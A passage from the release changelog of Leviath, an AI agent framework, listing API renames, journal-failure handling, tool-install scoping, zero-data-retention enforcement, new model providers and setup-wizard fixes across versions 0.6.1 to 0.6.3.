  `SpawnAgentInput` is now called. `Run.agentName` is now `Run.blueprintName`,
  since it holds the installed blueprint's name.

  The argument that scopes a read to one blueprint is now `blueprint:` rather
  than `agent:`, on `scripts`, `tools`, `validateBlueprint`, `putScript` and
  `deleteScript`. The field that names that blueprint is now `blueprint` on both
  `Script` and `ScriptTool`. The tool inventory agrees with it: the
  `ToolOrigin` value for a `.rhai` script in one blueprint's own `tools/` is now
  `BLUEPRINT_SCRIPT` rather than `AGENT_SCRIPT`.

  The self-update job names the files it installs. `startUpdate`'s `agents:`
  argument is now `blueprints:`, `update.agents` is now `update.blueprints`,
  `UpdateAgentEntry` is now `UpdateBlueprintEntry`, and `UpdateStep.AGENTS` is
  now `UpdateStep.BLUEPRINTS`. `POST /api/update` still takes an `agents` flag
  and still records a step spelled `agents`, so a REST client needs no change.

  Field, type and enum descriptions throughout the schema now say blueprint for
  the files and run for the execution, wherever they said agent for one of the
  two. The wording is all a reader sees; nothing a client selects moved with it.

  In the live frames, `AgentSpawned`, `AgentStatusChanged`, `AgentSpend` and
  `AgentCompleted` are now `RunSpawned`, `RunStatusChanged`, `RunSpend` and
  `RunCompleted`. The `RunEventType` values that select them are now
  `RUN_SPAWNED`, `RUN_STATUS_CHANGED`, `RUN_SPEND` and `RUN_COMPLETED`.

  A blueprint is what an author writes, a run is one execution of it, and an
  agent id is the live handle in the world that a run outlives. So `agentId` is
  untouched, on every one of those frames included: it is that handle, and
  nothing else names it. The REST routes, their JSON and the `/ws` frames are
  unchanged, `agent_status` and its siblings included.

- The `id` field on `Run`, `Blueprint`, `UpdateJob` and `BulkExport` is `ID!`
  rather than `String!`, which is what implementing `Node` takes. The value is
  the same string it always was, so nothing on the wire moves; a generated
  client sees the id type it would see for any other id.

- `submit_output`'s recorded `artifacts` are typed. The tool takes a bare path or
  an object with a name and a type, and each entry now comes back as whichever of
  the two the model wrote, rather than as raw JSON a client had to sniff. A
  fan-out item's `context` stays raw JSON, and its description says why: the shape
  is a contract between one blueprint's own stages.

- Descriptions on the GraphQL fields where what they leave out mattered. `logs`
  says that empty covers a stage that has written nothing and a stage that is not
  there. `fileUrl`, `blobUrl` and `artifactUrl` say they mint a link without
  looking for what it names, so a 404 comes from following it. `probeModels` says
  what becomes of the key it is handed. A region seed's tool arguments say why
  they have no fixed shape. `metadata` says it is for a caller's own labels rather
  than a typed extension point, and the spawn input's `yolo` and `noSeedCommands`
  each say that null is `false` rather than a third state. `callbackSecret` says
  it is ignored without a `callbackUrl`, since there is no webhook to sign.

- A run whose journal cannot be written is failed instead of carried on. The
  daemon retries the append; if the second attempt fails too, the run ends with
  an error naming the file that could not be written. Until now every
  persistence failure was a log line and nothing else, so a run went on calling
  tools and spending money while the record of what it did was being dropped -
  and anyone reading that record afterwards saw a run that had never done any of
  it.

  **A deleted run is not a failure.** Removing a run (the dashboard's `d`,
  `DELETE /api/runs/{id}`, `rm -rf`) makes every later write for it a no-op on
  purpose, and that is still silent: the daemon tells the two apart by looking
  for the run's directory, not by the error it got. Only a genuine write failure
  - a full disk, a read-only mount, a permission - ends a run.

- The daemon counts what its persistence lane writes and loses, and says so.
  `lev doctor` runs a `journal` check that fails when anything has been lost,
  naming the run and the file; `lev ps` prints a line under the table for the
  same; and `POST /graphql`'s new `journal` field carries the counters, so a
  console can show it. A daemon whose journal has been failing for an hour used
  to answer every request and report every lane as idle.

- **GraphQL:** a region or a stage a manifest names is served as the object it
  names, rather than as a string. `TransitionEdge.target` is the `Stage` the edge
  leads to; `TransitionGate.requireRegions`, `TransformConfig.carry`, `compact`
  and `clear`, `StageContext.regions`, `hide` and `reset`,
  `ToolRouting.defaultRegion`, `ToolRouteOverride.region`, `OutputRoute.region`,
  `FileTrackingConfig.region`, `Region.sourceRegion`, `FanOut.resultsRegion`,
  `FanOut.workerStage`, `FanOut.mergeStage`, `InteractionPoint.documentRegion`
  and the gate's `region`, `requireRegionUpdated`, `requireNoOpenItems` and
  `requireRegionEntries.region` all resolve now.

  Each one keeps the name beside it, because a name can resolve to nothing: read
  `targetName`, `regionName`, `requireRegionNames`, `carryNames`, `hideNames` and
  their siblings for what the author wrote. A resolved field is null and its name
  field is set where the blueprint declares no such region or stage, which
  happens for a reference a later edit broke, and for the four regions the
  runtime always carries (`conversation`, `tool_results`, `final_output`,
  `stage_instructions`) when no layout declares them. A region also says which
  stage declared it, through `Region.declaredByStage`, which is null for one the
  blueprint declares run-wide.

  A tool stays a name on every one of these, and each field's description says
  why: a manifest names MCP server tools, group tokens such as `@builtin`, and
  tools a machine does not have, none of which the `Tool` interface describes.
  Read `tools` for what this machine offers. `ToolPermissionRule.policy` is
  non-null, and a word the manifest parser would refuse reads as `ASK`, which is
  what the dispatcher makes of it.

  To migrate: add `{ name }` under each field listed above, or switch to the
  `…Name` field beside it where a bare string is what your client wants.

- **GraphQL:** a blueprint argument is a `BlueprintInput` rather than a name, and
  a region argument is a `RegionInput`. `spawnRun(input:)` takes
  `blueprint: { name: "coder" }`, `RunFilter` and `bulkExportRuns` take
  `blueprint: { name: "coder" }`, `tools` and `scripts` take
  a `BlueprintInput` on `blueprint:`, and `validateBlueprint` takes
  `blueprint: { content: "<manifest>" }` in place of a `manifest:` argument.
  `sendMessage(targetRegion:)` and `SpawnRunInput.regions[].region` take
  `{ name: "plan" }`.

  A `BlueprintInput` may also carry a `digest`, which is the revision the caller
  believes is installed. A digest that does not match answers `CONFLICT` naming
  both, and a digest on a name nothing is installed under answers `NOT_FOUND`, so
  a blueprint edited under a client is loud rather than silent. Without a digest
  nothing is read on the way in, and the behaviour is exactly what it was.

- `Tool` is an interface over `BuiltinTool`, `SubagentTool` and `ScriptTool`. A
  script always has a file and a built-in never does, so the file, the owning
  blueprint and the declared capabilities are fields on the one that has them
  rather than nulls on all three. Every entry now also carries the tool's description
  and the JSON Schema of its arguments, on both surfaces: the inventory had them
  and dropped them, so a picker showing what a tool takes had to compile the
  script itself.

- `install_tool` is two tools, because it only ever did the wide one.
  `install_self_tool` writes into the calling blueprint's own `tools/`, where
  only that blueprint's runs see it; `install_global_tool` writes into
  `~/.leviath/tools/`, where every agent on the machine that asks for script
  tools does. The old name still works and still means the wide one, so nothing
  that grants or calls it changes.

  One agent learning something armed every agent with it, and the name said
  nothing about that. Neither half falls back to the other: an agent with no
  blueprint directory to write to is told so rather than quietly installing
  machine-wide, which is the mistake the split exists to make impossible.

- A blueprint says when its runs look for tools again, with a third answer that
  did not exist: `[agent] tool_rescan` takes `at_spawn` (the default),
  `after_writes`, or the new `before_dispatch`, which looks at the scanned
  directories before each batch of tool calls as well as before each turn.

  What that catches is a tool nobody told the daemon about. `after_writes` fires
  on a flag the agent's own `write_file`, `edit_file` or `install_tool` sets, so
  a tool written by a shell command, by a script tool, or by a sub-agent sharing
  the workdir stayed invisible for the whole run. `before_dispatch` looks at the
  directories instead of waiting to be told, and notices a tool that was edited
  or removed as well. The check is a `stat` per scanned directory per batch, and
  re-reads only what changed. `dynamic_tools = true` is the older spelling of
  `after_writes` and still reads as it, so no blueprint has to change.

- `addMcpServer` takes the `headers` the REST route has always taken. An HTTP
  MCP server that authenticates with an `Authorization` header could be added
  over REST and not over GraphQL, so adding one there produced a server that
  could never answer. Three more fields the REST side already served are served
  here too: a config error's `since`, and which tool credentials the daemon can
  see, by name, on both the daemon status and the link frame.

- Names on the GraphQL surface say what they answer. `Run.toolCalls` is
  `toolCallCount`, because it is a number and the calls themselves are
  `executions`. `Run.logs(tail:)` is `tailBytes`, which is what it counts.
  `StageVisit.active` is `inProgress`, so it stops sharing a name with the two
  `active` fields that are clocks. `Script.source` is `foundAt`, leaving
  "source" to mean one thing.

  Seven fields that carried a word now carry a value: a tool's `origin`, an MCP
  server's `transport` and `auth`, an update job's `status` and each step's
  `step` and `status`, a context region's `kind`, and what a yolo profile does
  with tools, questions, checkpoints and the gate. The REST routes still carry
  exactly the words they always did. An MCP server also answers `configError`
  now: `transport: INVALID` said a server was broken and nothing about why,
  which left reading the config by hand as the only way to find out.

- `lev update` and `POST /api/update` grew a fourth step, `keys`, which
  respells renamed blueprint keys in the blueprints you wrote. The bundled ones
  are replaced wholesale by the step before it, so they need nothing.

- Three settings are spelled the way they behave. `[sandbox] persist` is
  `keep_warm`: it keeps one container warm across a run's stages, and the
  container is torn down when the run ends either way, so `persist` promised a
  lifetime it never gave. `[stages.<stage>.tool_routing] persist` is
  `keep_results`: it decides whether a tool's result stays in the region it was
  routed to or goes to `scratch`, which has nothing to do with surviving a stage
  change. A custom region's `persistent` is `pinned`: it means the region is not
  evicted during the run, not that anything outlives it. The same `[sandbox]`
  key in `config.toml` was renamed with it, as was the GraphQL field on each
  (`keepWarm`, `keepResults`, `pinned`) and the `pinned` entry a Rhai
  `region_custom` returns.

  **Nothing has to change.** Every old name is still read, and reads exactly as
  it did, so a blueprint or config written before this runs untouched. What is
  new is being told: `lev validate` notes each old key with what the setting
  actually does, and `lev update` now offers to respell them in your own
  blueprints and in `config.toml`, listing every line first and writing nothing
  without a yes. The rewrite replaces the key and nothing else, so comments,
  spacing and key order survive it. Written both ways in one table, the current
  name wins and `lev validate` says the old line is dead.

- A tool execution is told apart from the tool call it was carrying out. The
  provider's call id was the only identity a completed call had, and a provider
  may reuse one across a retry or a reissue, so two attempts at one call could
  not be told apart afterwards. Each attempt now gets an id minted here at
  dispatch, and the provider's id travels beside it as correlation. A stage visit
  gets an id the same way, having been identified by its position in a capped
  list: the hundred and twenty-ninth visit took the first one's identity, and
  everything recorded against it moved with it. Old journals stay readable and
  carry no ids rather than invented ones.

- A run resumed after a crash records what it gave up on. A call with no
  journaled result is one nobody saw the end of, and the resume lands a stand-in
  and carries on rather than re-running it. The journal said nothing about that
  until now, so a batch cut off mid-flight read exactly like one that never
  started. Each such attempt is now recorded as indeterminate, which is a state
  and not a missing value: a completion that never arrived is not evidence of
  success.

- The persistence lane says what became of an append. A tool batch waits for its
  journal record before running, and that wait used to end in a bare signal, so a
  failed write was invisible at the point it mattered. The answer now says the
  record landed and at which byte position, or that this world keeps no journal,
  or that the write failed. Only the last is a problem, and it is now said out
  loud.

- A run keeps its own copy of the blueprint it executed. Spawn writes the
  manifest into the run's directory and records its SHA-256 as
  `blueprint_digest`, so "what did this run execute" stays answerable after the
  installed file is edited or deleted, and a daemon restart resumes a run on the
  manifest it started with rather than on whatever the file says by then. Only
  the manifest is frozen: scripts it names are still read from the installed
  agent directory. Runs recorded before this carry no copy and no digest, and
  fall back to the installed file exactly as before.

- A run that has already finished now answers `409` to pause, resume and
  cancel, on both surfaces, rather than `404`. "Not found" about a run sitting
  in the listing reads as a wrong run id, and sent people looking for a run
  that was right there. The message names the state the run finished in.

## 0.6.3 - 2026-09-19

### Changed

- The performance probes and the live-test harness (`harness.sh`,
  `mock.py`, `daemon_drive.py`, `dash_pty.py` and the rest of
  `perf-tools/`) moved to
  [leviath-benchmarks](https://github.com/GEMISIS/leviath-benchmarks)
  under `perf/`, with their baselines. `CONTRIBUTING.md` shows how to run
  them against a local build. `codeql_summary.py` stays here, in
  `scripts/`.
- The **What is Leviath?** page opens on a table of six words: blueprint,
  stage, transition, run, region, and agent. A blueprint is the files you
  write (`agent.leviath` and the tools and scripts beside it), a run is one
  execution of it, and a region is part of a run's memory. The glossary
  says the same.

### Fixed

- `lev dash` stays quick with thousands of runs. The runs directory is read
  on a thread of its own, so the dashboard draws and takes keys at once
  (the list says "Loading runs…" for the moment before its first read), and
  a key or a scroll never waits on the disk. Scrolling or moving the mouse
  quickly no longer leaves the list scrolling on by itself after you stop.
  On 5,000 runs the list shows in about 120 ms, down from 1.3 seconds, a key
  answers in about 10 ms, down from 160 ms, and a fast trackpad scroll
  settles in about 15 ms, down from 21 seconds. A finished run's page no
  longer re-reads its whole history once a second.

## 0.6.2 - 2026-09-18

### Changed

- Leviath no longer reads a `.env` file from the working directory unless
  you ask: set `load_dotenv = true` in `config.toml` (the **Load ./.env**
  switch on `lev setup`'s advanced screen), or run one command with
  `LEVIATH_LOAD_DOTENV=1`. The directory `lev` runs in is often a repository
  someone else wrote. If your keys live in a `.env`, turn the switch on.
- `lev models list` prints, under the table, each provider it could not
  list and why, and exits with an error when not one of them answered.
  `--json` rows from such a provider carry `listing_error`. `lev setup`,
  `lev models list` and `lev doctor` print a provider failure in the same
  words, with the transport's own cause (`dns error: failed to lookup
  address`) rather than "unreachable - check your network".
- A run paused because its provider did not answer says which way:
  `paused: provider unreachable`, `provider timed out` or `provider failed`,
  with blockers `provider_unreachable`, `provider_timed_out` and
  `provider_failed` on the API. Before, every one of these, a slow call and a
  server error included, read `paused: needs providers`. `lev ps` lists what
  happened to each paused run under the table, and the watchdog's pause
  names the provider's last error.
- `gpt-5.5`, `gpt-5.4` and `gpt-5.4-pro` are sized at 922,000 tokens, the
  budget prompt and reply share on the Responses API, as `gpt-5.6` already
  was. `gpt-5.4` had been sized with the 272,000-token family.

- The OpenAI provider calls OpenAI's Responses API instead of Chat
  Completions, with `store: false` on every request. A stage's
  `reasoning_effort` and `response_format` parameters are translated to
  `reasoning.effort` and `text.format`, and a reasoning model's chain of
  thought is replayed on the next turn. OpenRouter, Ollama and
  OpenAI-compatible endpoints still use Chat Completions.
- The Google provider calls Gemini's Interactions API instead of the
  OpenAI-compatible endpoint, with `store: false`. Video now reaches Gemini
  models. `google_base_url` names the native API root
  (`.../v1beta`); a URL ending in `/openai` is read as the root above it,
  and a gateway that speaks only the compatible API moves to an
  `openai-compatible` endpoint entry.
- `[mime] max_part_bytes`, left unset, is the largest part a configured
  provider takes (1 GiB with Meta, 500 MiB with Anthropic) rather than a
  fixed 32 MiB. A value you set still wins.
- A stored part the model takes is held to its provider's documented inline
  limits; a part over one reaches the model as its stand-in with the
  reason, rather than a refused request.
- The setup wizard's cards read Google, Meshy, OpenAI Codex and Ollama,
  with what each is in its description.
- A stage that should produce video or audio and gets only text is nudged
  to try again, as an image stage already was.
- `lev serve` answers The Lair's connect-time requests from memory. Every
  run listing reads through one parse cache over the runs directory, filled
  at start-up and read off the async runtime, so a page of fifty costs a
  stat per live run rather than a parse of every run on the machine; the
  tree routes walk a parent map built once instead of re-scanning the list
  at every level. `GET /api/models` answers from a catalogue built once per
  config and refreshed behind a stale answer, with the providers asked side
  by side and each given five seconds; only the first request for a config
  waits, and that wait is bounded. On a machine with about a thousand runs
  the console's connect burst went from about 0.9 s to about 4 ms, and
  `/api/models` from about 1 s to under a millisecond once warm.
- `lev serve` compresses a body over a kilobyte for a client that accepts
  gzip or brotli, and its CORS answer lets a browser keep a preflight for
  an hour rather than asking again about every request.
- `lev daemon install` points the supervisor's stdout and stderr capture at
  `daemon.stdio.log` rather than `daemon.log`, which the daemon now writes
  and caps itself. Run `lev daemon install` again to pick that up. A daemon
  whose stderr is not a terminal no longer copies its log there.
- `lev setup` sets a provider up in a modal rather than on a screen per
  provider. The Providers screen lists the providers this install has;
  **Add a provider** asks how it is reached, what it makes, and which one,
  then opens the provider's card with three ways out: **Verify and use**,
  **Skip verification and use**, **Cancel**. Enter on a listed provider
  reopens its card and `d` removes it, clearing its key when you finish.
  The wizard will not continue past that screen, or finish, with no
  provider configured. Configuring a provider no longer puts it in the
  provider priority on its own: the reorder modal takes a configured
  provider in or out with Space, keeping at least one. The quit dialog
  lists the choices that would be discarded.
- A bare model name is served only by providers in `provider_order` (or
  by `default_provider` alone when the order is empty). A configured
  provider left out of the list is never chosen for a bare name and stays
  reachable by an explicit `provider/model` or a `fallback_order` entry;
  before, every configured provider could serve a bare name, ranked behind
  the listed ones. The rule that kept a subscription transport off bare
  names unless listed now applies to every provider, so that special case
  is gone. `lev validate` and its `no-reachable-provider` lint judge open
  entries the same way.
- `PUT /api/config` takes `null` for `anthropic_key`, `openai_key`,
  `google_key`, `openrouter_key` and `bedrock_key` to clear a key, taking
  the provider out of the install the way the wizard's remove does; an
  empty string is a 400.

### Added

- Yolo profiles have documentation of their own. [Write your first yolo
  profile](https://leviath.dev/docs/first-yolo-profile) walks one profile from
  `lev yolo init` to a run, and [Yolo
  profiles](https://leviath.dev/docs/yolo) is the reference: every field, the
  order a verdict is decided in, the shell rules, and what a profile can never
  loosen. They were previously a section inside the `config.toml` reference.
- `read_file_bytes(path)` for Rhai tools: a workdir file's exact bytes as a
  blob, ready for `write_part`. A picture a shell command rendered, or a
  design someone dropped in the workdir, can now become a part without
  going through base64 text, which the 900 KB shell output cap cut short.
  Gated and confined like `read_file`, and refused past
  `[mime] max_part_bytes` before the file is read.
- `[model_providers.<name>] kind = "openai"`: OpenAI's own provider, on the
  Responses API, at a host of its own under the name you give it. Several
  sit side by side, each with its own `base_url` and `api_key`, so two Azure
  resources behind different gateways work at once.
- `auth_header` on an `openai` or `openai-compatible` entry sends the key in
  that header (`api-key`, `Ocp-Apim-Subscription-Key`) instead of as a bearer
  token.

- `write_file` takes an optional `append`. Set to `true`, the content goes
  on the end of the file, which is created if missing. A file too large for
  one reply can now be written in parts, and file tracking keeps the parts
  together under the one path.

- OpenAI's image (`gpt-image-2` and the rest), video (`sora-2`,
  `sora-2-pro`), speech (`gpt-4o-mini-tts`, `tts-1`) and transcription
  (`whisper-1`, `gpt-4o-transcribe`) models run as stages that hand back
  images, videos, audio and transcripts.
- Google's image models (`gemini-3.1-flash-image`, `nano-banana-pro-preview`),
  Veo 3.1 video, Gemini speech (as WAV) and Lyria music run the same way.
- AWS Bedrock's Stability image models (Stable Image Core and Ultra, SD3.5
  Large and the editing tools) and Nova Canvas run the same way.
- Unit prices for media models (per image, second of video, hour of audio,
  million characters or music clip) are read from LiteLLM by
  `cargo xtask prices`; a hand-written row still wins, and is kept only
  where LiteLLM has no price. `gpt-4o-mini-tts` is priced by the length of
  the audio it returns, read from the file.
- `lev setup` files a provider under every kind it makes (text and images,
  video, speech and audio, 3D models), and typing at "Add a provider" finds
  one by its name or what it does.
- A new tutorial, [Build an advanced agent](/docs/advanced-agent), builds an
  agent that turns an idea into concept art and a short film on an OpenAI
  key. The mime page is now called "More than text".
- **xAI** as a provider (`XAI_API_KEY`), with its model list, windows,
  aliases and prices read live, the cost each call reports recorded as its
  cost, and the image (`grok-imagine-image`), video (`grok-imagine-video`),
  text to speech (`grok-tts`) and speech to text (`grok-stt`) models run as
  stages that produce parts.
- **Grok** as a subscription provider: sign in with a browser
  (`lev auth login grok`) and bill Grok to a SuperGrok or X Premium+ plan.
  Signing out revokes the session at xAI.
- **Meta** as a provider (`META_AI_API_KEY`): Muse Spark, its contributor
  models (flagged, and refused under zero data retention, since Meta trains
  on them), Muse Image and Muse Voice Transcribe.
- Large images, PDFs, video and audio upload once to the provider's own
  file storage (Anthropic, OpenAI, Google, xAI, Grok, Meta) and are named by
  id on later turns, retries and stages. Nothing uploads under zero data
  retention or with `[providers] file_uploads = false` (a Defaults row in
  `lev setup`, `--file-uploads`, and a `PUT /api/config` key). A run deletes
  its uploads when it finishes or is deleted; each also expires after
  `[mime] provider_file_ttl_secs`.
- Subscription quota: `lev auth status` and `lev providers quota` show how
  much of a Codex or Grok plan is used and when each window resets, `lev
  doctor` warns when a limit is reached, and `GET /api/providers?quota=true`
  carries the reports. The accounts are asked side by side and each is given
  its own bound, so one that will not answer costs one wait rather than one
  per subscription. The daemon keeps the reading for a minute, fifteen
  seconds when an account could not be read, so a providers page can ask
  every time it opens: `X-Leviath-Quota-Age` and `X-Leviath-Quota-Complete`
  say what you got, and `?refresh=1` reads the accounts again. Announced as
  the `providers.quota` capability.
- A model that bills long prompts at a higher rate is billed that way, and
  shown: a `+` beside its price in `lev models list`, both rates in `lev
  models show`, and a `long-context-price` note from `lev validate`. Model
  choice does not change.
- `lev models list` marks with `!` a model whose retention conflicts with
  your settings, and takes `--produces <MIME_TYPE>`. Media models show a
  unit price (`0.05/s`, `0.01/img`).
- `lev mime list` prints the part ceiling in force, whether uploads are on,
  and each configured provider's limits.
- `cargo xtask prices` covers Meta and xAI, reads LiteLLM's long-context
  tiers, keeps hand-written unit prices for media models and reports one not
  checked in 90 days, and reports window drift for xAI and Meta.
- `GET /api/models` carries `X-Leviath-Catalog-Age` and
  `X-Leviath-Catalog-Complete`, takes `?refresh=1` to ask the providers
  again, and announces the `models.cached` capability.
- `perf-tools/serve_latency.py --burst` times the console's connect-time
  requests fired at once, and `--accept-encoding` records compressed sizes.
- `lev rage` packs the logs and settings a bug report needs into one zip,
  with every key removed: `lev doctor --offline`, the daemon's state and
  log, the config file with its keys taken out, every installed blueprint,
  and, for a run, its metadata, stages, context, journal, media and
  blueprint. A small screen asks what the problem was about (`--about`)
  and which run (`--run`) or blueprint (`--agent`); `--note` adds your
  words, `--output` names the zip, `--no-blobs` leaves media out, and
  `--non-interactive` skips the screen. Nothing is uploaded. The zip keeps
  the task text, the model's replies, tool output and file contents, and
  says so before you share it. The new Reporting issues guide has the rest.
- The daemon writes its own log to `~/.leviath/daemon.log`, however it was
  started; before, a daemon `lev run` started for you logged nowhere. The
  file is capped at `[observability] log_file_max_bytes` (5 MiB by
  default, `0` never rolls) with one rolled `daemon.log.1`, and a changed
  cap applies on the next run without a restart.
- `lev serve` writes its own log too, `~/.leviath/serve-<name>.log`, one
  per server: `--name` names it, and the port does when no name is given,
  so two servers side by side keep separate logs and a restart on the same
  port keeps rolling the same one. The same cap applies, read when the
  server starts. `lev rage` packs every serve log into a bug report.
- A **What is Leviath?** page opens the docs, before Getting Started: the
  problem a long agent run has, what a blueprint, regions, the daemon and
  the journal do about it, what Leviath is not, and who it is for. Written
  in plain words for someone who runs a coding agent and has never opened a
  framework's docs.

- `[providers] <provider>_headers` (`anthropic_headers`, `openai_headers`,
  `google_headers`, `openrouter_headers`, `meshy_headers`, `bedrock_headers`):
  extra headers sent after the provider's own on every request to its host,
  for a gateway named in `<provider>_base_url` that wants a token or a tag of
  its own. Meshy's asset downloads and Bedrock's AWS-only routes are not sent
  them. Kept out of logs the way the keys are.
- `zero_retention_request` on a `[model_providers.<name>]` endpoint names
  the built-in provider whose per-request zero-retention fields the host
  takes (`openai` sends `store = false`, `openrouter` the `provider.zdr`
  routing fields), so an Azure OpenAI deployment or an OpenAI-shaped gateway
  is sent them with the switch on. The data retention page shows both.
- Which models can give zero data retention is now read per model where a
  provider publishes it. Bedrock's model listing says which data retention
  modes each model may be served under, and a model it never offers under
  `none` (every OpenAI model on Bedrock, Claude Fable 5) is refused up front
  under `[providers] zero_retention` rather than reported unavailable by
  Bedrock mid-run; an account set to `inherit` is read as serving each model
  under that model's own default, where it was read as zero. OpenRouter's
  `GET /endpoints/zdr` list is read the same way, so a model with no
  zero-retention endpoint is refused before the request goes out.
- `lev validate` reports it before a run does: `retention-not-zero` (error)
  for a stage whose model would be refused under the switch, and
  `retention-fallback-dropped` (warning) for a fallback that failover would
  skip, each with the provider's reason.
- The setup wizard's Defaults screen has a **Zero data retention (ZDR)**
  switch whose help spells out what it does, with an agreement row for each
  chosen provider that settles retention by contract (Anthropic, OpenAI,
  Google). Headless: `lev setup --zero-retention true` and
  `--zero-retention-agreements anthropic,openai`.

### Fixed

- An MCP tool's name is now always exactly `<server>__<tool>`, with nothing
  appended. A tool whose advertised name was already taken used to be renamed
  with a `_2` suffix, which no blueprint, `[mcp_overrides]` key or grant could
  have predicted and which changed with the order servers happened to connect
  in. The name can now be read straight off `config.toml` and written down
  before the server has ever been reached. A name that genuinely collides is
  refused, and the daemon log says which two names ran into each other.
- An `[[mcp_servers]]` name must be letters, digits, `_` or `-`, and no two
  entries may share one. Both are refused when the config loads, by
  `lev doctor`, `lev mcp add` and `POST /api/mcp/servers`. The name is used
  verbatim in every one of that server's tool names, and a model provider
  refuses a tool name containing anything else. Leviath no longer rewrites the
  offending character, because `my.tools` and `my_tools` would both become the
  prefix `my_tools` and then two servers would claim one set of tool names. A
  dot and an underscore are different characters. A server name imported by
  `lev setup` from another tool's config is still adjusted to fit, and the
  wizard shows the name it will write.
- `[mcp_overrides]` in `policy.toml` now applies. It sets an MCP tool's
  sensitivity, direction and clearance for the taint gate, and it had never
  reached a tool in any spelling: the loader keyed overrides by
  `<server>.<tool>` while the gate looks them up by the name the tool is
  dispatched under, `<server>__<tool>`. An override was parsed, stored, and
  never read, so a call you believed you had restricted was gated on the
  tool's default classification. Write it as
  `[mcp_overrides.<server>.tools.<tool>]`, where a dotted server or tool name
  needs no escaping; the flat `[mcp_overrides.<server>__<tool>]` that
  `lev policy add` writes is also read, so editing an allowlist rule no longer
  drops every override in the file. `lev policy list` prints the name each
  override landed on.
- A run that hands back a file a model or provider made (a mesh, an image)
  hands back its own file, not one an earlier run of the same agent left in
  the working directory under the same name. The run's part is looked for
  before the disk, and a different file already at that path is left alone:
  the part is written beside it as `<stem>-<sha8>.<ext>`, and that is the path
  the answer records. Set `overwrite_artifacts = true` in the blueprint's
  output table, or in `[mime]` in `config.toml`, to replace the file instead.
- An OpenAI-compatible endpoint can talk to OpenAI's reasoning models. They
  refuse `max_tokens` with `400 unsupported_parameter`; the request is sent
  again with the cap as `max_completion_tokens`, and the model is remembered.
- An OpenAI-compatible endpoint serving a vendor's model under its own id
  (Azure's `gpt-5.5`) is sized from that vendor's table, not the 128,000-token
  guess for a model nothing knows.
- Zero data retention refuses every call to a model that keeps something,
  not only a stage's at spawn: the run's title call, compaction and content
  summaries, the routing call at a stage boundary, `lev test` and the
  `lev doctor` probe. A blueprint whose compaction model keeps something is
  refused at spawn, and turning the switch on under a running daemon holds
  from the next call. The routing call now carries the zero-retention request
  fields too.
- `lev doctor` reports a provider whose listing failed as a failed inference
  check with the error, not "lists no model to probe with".
- A provider whose model list the daemon could not read is recorded as a
  failed check with the error, so `lev setup` opens on it.
- A media stage whose prompt sits in a pinned region (the task) was sent
  "Begin." as its prompt, so an image or 3D model made something unrelated.
  The runtime's placeholder turn is no longer read as the prompt.
- A stage on an image or video model no longer warns that its tools are not
  advertised when the only tool is `submit_output`.
- A streamed reply that reached Leviath in one read no longer ends as "the
  stream ended before the model said it had finished". The reader stopped at
  the first event it had nothing to pass on and waited for bytes that had
  already arrived, so a short, fast reply lost its ending and the run paused.
- A tool call cut off by the output cap no longer kills the run on the
  next request. The call was refused, but its half-written arguments stayed
  in the conversation as plain text, and every later request sent them that
  way. Anthropic answers `400 tool_use.input: Input should be an object`, and
  Ollama refuses it too. A 400 is never retried or failed over, so the run
  ended in an error, and a paused run resumed or recovered after a daemon
  restart hit the same wall. Requests now carry those arguments as
  `{"_raw": "..."}` beside the refusal the model already got, which is what
  Bedrock requests already did.

- A model whose tool call keeps getting cut off is told how to fix the
  call instead of just what went wrong. The refusal says the limit is
  raised for the next reply, how to split this tool's call (`write_file`
  with `"append": true`, smaller `edit_file` changes), and, from the second
  cut-off in a row, not to resend it and how many tries are left. A fourth
  cut-off tool call in a row is a stage error: it takes the stage's `error`
  edge, or fails the run when there is none. Before, such a model was paid
  in full for every attempt until `max_iterations` stopped it, and the run
  could then report complete with the work undone. Only cut-offs in a row
  count, so replies that are not cut off never add to it, however many tool
  calls they make.

- `lev setup` no longer shows every configured provider as "not checked
  yet". What a provider said the last time anything asked it is recorded in
  `~/.leviath/model_capabilities.json`, beside its model list: by the daemon
  when it reads the model lists at start-up, by `lev models` for each
  provider it lists live, and by the wizard's own checks. The wizard opens on
  that record, with its models and "checked 2 hours ago", as long as it was
  made with the key the config holds now. The file stores an HMAC of the
  key under a random per-install key kept in
  `~/.leviath/provider-check.key`, never the key, and `lev rage` never packs
  that file.

- `lev doctor` no longer fails its `resolve` check with "resolved to
  'anthropic', which is not configured" on an install whose only provider
  is something else and whose config sets no `override_model` or
  `fallback_model`. That placeholder was the resolver's last resort for a
  stage naming no model, not a finding about the config. The check now
  passes on the first configured provider in `provider_order` (or
  `default_provider`), the inference and daemon checks that used to be
  skipped run with a model picked from that provider's catalogue, and the
  inference line names which. With nothing in the preference configured
  the check fails loudly, naming the provider the config asked for and
  what is registered. `GET /api/doctor` reports the same.

- The mkcert recipe on the API page prefixes both mkcert commands with
  `TRUST_STORES=system,nss`, and the page and the troubleshooting guide
  explain the `keytool -list` / `Keystore file does not exist` stop that
  mkcert 1.4.4 hits, on install and on issue alike, when `JAVA_HOME` names
  a directory with a `keytool` but no `lib/security/cacerts`, as the
  Homebrew openjdk keg does. The Lair never needs the Java trust store.

- `lev setup` no longer runs a long label into its value: the label column
  on the Defaults and Limits screens, the name column on the Agents and MCP
  screens, and the value column of the priority reorder are each as wide as
  their widest entry plus a gap. The chooser wraps a long note under its
  column instead of cutting it at the edge, and a click on the wrapped part
  still lands on that row. A window too narrow for the step trail shows
  "Step n of 7: Title" in the header instead of a trail cut at the border.

- The `lev setup` provider window no longer moves the Providers screen
  under it. The screen kept drawing its highlight and viewport from the
  cursor the window was steering, so every arrow press in the window also
  walked the list behind it.

- An OpenAI-compatible endpoint entry carrying `retention` refused to load
  as having an unknown key, though the docs said to write it there.
- Under `[providers] zero_retention`, the run-title call and compaction
  summaries went out without the per-request zero-retention fields, though
  both carry the run's own text; they now ride those calls the way they
  ride a stage's request.
- A running daemon judged a spawn under `[providers] zero_retention` by the
  Bedrock account mode it read when it started, so `lev providers retention
  set zero` (which sets the mode to `none`) was followed by a refusal
  naming the old mode until the daemon restarted. While the switch is on
  the daemon now reads the mode again before every spawn.
- `lev providers retention` names the Bedrock models never served under
  mode `none`, and any unavailable to the account as things stand with
  Bedrock's reason (a mode the model is not served under, a missing access
  grant), so a refusal is explained before a run meets it.
- Under `[providers] zero_retention`, a fallback that keeps something is
  dropped from a stage's failover list at spawn, with a line in the stage's
  log; only the model the stage starts on was checked before, so a failover
  could reach a model the switch should have kept the request from.

## 0.6.1 - 2026-09-15

### Added

- Data retention is a thing a provider answers, and zero retention a thing
  you can ask for. `lev providers retention` says what each configured
  provider keeps of a request and how that is controlled: a per-request
